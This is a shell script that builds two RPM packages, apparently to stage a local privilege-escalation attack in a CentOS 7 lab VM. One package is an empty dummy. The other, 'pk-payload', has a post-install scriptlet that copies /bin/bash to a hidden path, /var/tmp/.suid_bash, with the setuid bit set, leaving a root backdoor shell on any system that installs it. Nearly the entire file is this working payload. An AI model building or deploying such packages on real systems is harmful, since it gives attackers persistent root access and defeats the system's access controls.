#!/bin/sh
# Build dummy + payload rpm as unprivileged labuser inside the VPS-local CentOS 7 VM
D=/tmp/rpmb_$$ 
mkdir -p "$D/SPECS" "$D/RPMS" "$D/BUILD" "$D/SOURCES" "$D/SRPMS"
cat > "$D/SPECS/dummy.spec" <<'EOF'
Name: pk-dummy
Version: 1.0
Release: 1
Summary: d
License: MIT
BuildArch: noarch
%description
d
%files
EOF
cat > "$D/SPECS/payload.spec" <<'EOF'
Name: pk-payload
Version: 1.0
Release: 1
Summary: p
License: MIT
BuildArch: noarch
%description
p
%post
install -m 4755 /bin/bash /var/tmp/.suid_bash
%files
EOF
rpmbuild --define "_topdir $D" -bb "$D/SPECS/dummy.spec" 2>&1 | tail -4
rpmbuild --define "_topdir $D" -bb "$D/SPECS/payload.spec" 2>&1 | tail -4
cp "$D/RPMS/noarch/pk-dummy-1.0-1.noarch.rpm" /tmp/pk_dummy.rpm
cp "$D/RPMS/noarch/pk-payload-1.0-1.noarch.rpm" /tmp/pk_payload.rpm
ls -la /tmp/pk_dummy.rpm /tmp/pk_payload.rpm
